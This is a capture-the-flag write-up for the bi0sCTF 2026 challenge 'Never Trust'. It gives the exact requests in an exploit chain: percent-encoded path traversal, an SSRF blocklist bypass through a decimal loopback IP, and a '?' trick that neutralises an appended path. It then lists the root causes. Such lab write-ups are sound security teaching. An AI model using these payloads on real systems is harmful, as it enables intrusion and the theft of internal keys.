---
title: "Never Trust"
ctf: "bi0sCTF 2026"
date: 2026-12-05
summary: "LFI qua encoded dot trong /assets lộ ops.json; SSRF bằng decimal IP 2130706433 để tới service nội bộ, lấy ticket export và flag."
tags:
  - lfi
  - ssrf
  - flask
flag: "bi0sCTF{NA/ypR31rtX8ECwEYs3j+w==}"
order: 6
---

**Target:** http://3.111.13.29:35447/
**Flag:** `bi0sCTF{NA/ypR31rtX8ECwEYs3j+w==}`

## Chain

1. **Path traversal in `/assets`** — app blocks literal `..` in the *raw* query but then
   `parse_qs` percent-decodes it, so encoded dots bypass the filter:
   ```
   GET /assets?name=%2e%2e%2f%2e%2e%2fruntime%2fops.json
   → {"service_key": "ops-3483e0", "admin_prefix": "/ops/v2/c55a977b"}
   ```
   (`runtime/ops.json` is written by `start.sh`; reads happen relative to `web/assets`.)

2. **SSRF host blocklist bypass** — `/api/query` only substring-checks the hostname for
   `127`, `localhost`, etc. The decimal IPv4 form `2130706433` resolves to 127.0.0.1
   via `getaddrinfo` and contains none of the blocked substrings:
   ```
   X-Amazhip-Url: http://2130706433:9821
   X-Amazhip-Token: x
   ```
   Internal service port (random 9000–9999, `127.0.0.1`-only) found by scanning 1000
   ports through the SSRF → **9821**.

3. **Path-append neutralization** — the gateway appends `/rest/api/2/myself` to the URL.
   Ending the URL with `?` pushes the suffix into the query string, keeping the internal
   path exact:
   ```
   X-Amazhip-Url: http://2130706433:9821/ops/v2/c55a977b/audit/export?
   X-Amazhip-Token: ops-3483e0          # leaked service key
   → ticket 97a765e69f83f387
   ```

4. **One-time ticket redemption** — same `?` trick with a dummy param to absorb the
   appended suffix:
   ```
   X-Amazhip-Url: http://2130706433:9821/ops/v2/c55a977b/audit/download?ticket=97a765e69f83f387&x=
   → flag
   ```

## Root causes
- Filter-before-decode ordering (encoded `..` traversal).
- Naive substring host blocklist vs. alternate IP representations.
- URL path concatenation without parsing (`rstrip("/") + "/rest/api/2/myself"`) — query
  injection neutralizes the forced path.
- Service key and admin prefix co-located in a file readable by the public gateway.
